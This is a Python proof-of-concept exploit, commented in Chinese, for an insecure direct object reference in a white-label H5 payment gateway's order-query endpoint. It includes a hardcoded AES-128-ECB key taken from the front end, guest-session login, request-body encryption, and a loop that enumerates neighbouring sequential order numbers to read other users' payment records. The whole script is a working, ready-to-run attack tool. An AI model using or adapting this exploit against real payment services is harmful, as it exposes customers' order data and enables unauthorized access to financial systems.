#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
白标 H5 支付网关订单状态跨用户越权查询（IDOR）
  接口: POST /p/api/v1/payment/query
  症结: 只按 orderNumber 查单，不校验归属；订单号全局自增可枚举

前置: 目标使用 x-yes-2 协议 + AES-128-ECB 请求体（key 在前端 bundle 里硬编码）
用法:
  python payment_query_idor.py --base https://API_HOST --site-id 420022 \
      --order YES_000003693330 [--own-order YES_000003693329] [--span 20]

判据: 用当前游客 session 查询不属于自己的 orderNumber
      -> {"code":0,"msg":null,"data":"<AES密文>"} 即成立
      1040100 = 查不到/无权限（基线对照用）
依赖: pip install pycryptodome requests
"""
import argparse, base64, json, secrets, sys, time
import requests
from Crypto.Cipher import AES

KEY = b"RZM15kr$Oh=IxG#o"          # AES-128-ECB，前端硬编码；换站需重新从前端取
BLOCK = 16
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")


def _pad(raw: bytes) -> bytes:
    n = BLOCK - len(raw) % BLOCK
    return raw + bytes([n]) * n


def _unpad(raw: bytes) -> bytes:
    return raw[:-raw[-1]]


def enc(obj) -> str:
    """dict -> base64(AES-128-ECB(JSON + PKCS7))，即接口要求的 body"""
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.b64encode(AES.new(KEY, AES.MODE_ECB).encrypt(_pad(raw))).decode()


def dec(b64: str) -> dict:
    raw = _unpad(AES.new(KEY, AES.MODE_ECB).decrypt(base64.b64decode(b64)))
    return json.loads(raw.decode())


def dec_maybe(v):
    if isinstance(v, str) and v and len(v) % 4 == 0:
        try:
            return dec(v)
        except Exception:
            return v
    return v


def make_session(base: str, site_id: int, device_id: str):
    s = requests.Session()
    s.headers.update({
        "User-Agent": UA,
        "Content-Type": "application/x-yes-2",
        "platform": "web h5",
        "Referer": base.rstrip("/") + "/",
        "Origin": base.rstrip("/"),
    })
    return s


def guest_login(s, base, site_id, device_id) -> str:
    body = enc({
        "siteId": site_id,
        "deviceId": device_id,
        "time": int(time.time() * 1000),
        "official_type": 1,
    })
    r = s.post(base.rstrip("/") + "/api/v2/auth/login/guest", data=body, timeout=20)
    print(f"[login] HTTP {r.status_code} {r.text[:300]}")
    j = r.json()
    data = j.get("data")
    if isinstance(data, dict):
        sid = data.get("sessionId") or data.get("session_id")
    elif isinstance(data, str):
        d = dec_maybe(data)
        sid = d.get("sessionId") or d.get("session_id") if isinstance(d, dict) else None
    else:
        sid = None
    if not sid:
        sys.exit("[!] 没拿到 sessionId，检查 body 加密/字段名/siteId")
    return sid


def query(s, base, sid, site_id, device_id, order_no: str) -> dict:
    body = enc({
        "orderNumber": order_no,
        "time": int(time.time() * 1000),
        "deviceId": device_id,
        "siteId": site_id,
    })
    r = s.post(base.rstrip("/") + "/p/api/v1/payment/query", data=body,
               headers={"sessionId": sid}, timeout=20)
    try:
        j = r.json()
    except Exception:
        print(f"[{order_no}] HTTP {r.status_code} 非 JSON: {r.text[:200]}")
        return {}
    if isinstance(j.get("data"), str):
        j["data_dec"] = dec_maybe(j["data"])
    print(f"[{order_no}] HTTP {r.status_code} code={j.get('code')} msg={j.get('msg')} "
          f"data={json.dumps(j.get('data_dec', j.get('data')), ensure_ascii=False)[:300]}")
    return j


def bump(order_no: str, delta: int) -> str:
    """YES_000003693330 -> 保留前缀与宽度，仅数字部分增减"""
    head = order_no.rstrip("0123456789")
    num = order_no[len(head):]
    return head + str(int(num) + delta).zfill(len(num))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="API 域名，如 https://xxx.example.xyz")
    ap.add_argument("--site-id", type=int, required=True)
    ap.add_argument("--order", help="要越权查询的(他人)订单号")
    ap.add_argument("--own-order", help="自己下的单，做基线并以其为基准遍历")
    ap.add_argument("--span", type=int, default=0, help="以 --own-order 为基准向两侧遍历 N 个序号")
    ap.add_argument("--device-id", default=secrets.token_hex(16), help="32 位 hex，可不填")
    a = ap.parse_args()

    s = make_session(a.base, a.site_id, a.device_id)
    sid = guest_login(s, a.base, a.site_id, a.device_id)

    if a.own_order:
        query(s, a.base, sid, a.site_id, a.device_id, a.own_order)
        for i in range(1, a.span + 1):
            for d in (-i, i):
                query(s, a.base, sid, a.site_id, a.device_id, bump(a.own_order, d))
    elif a.order:
        query(s, a.base, sid, a.site_id, a.device_id, a.order)
        if a.span:
            for i in range(1, a.span + 1):
                for d in (-i, i):
                    query(s, a.base, sid, a.site_id, a.device_id, bump(a.order, d))


if __name__ == "__main__":
    main()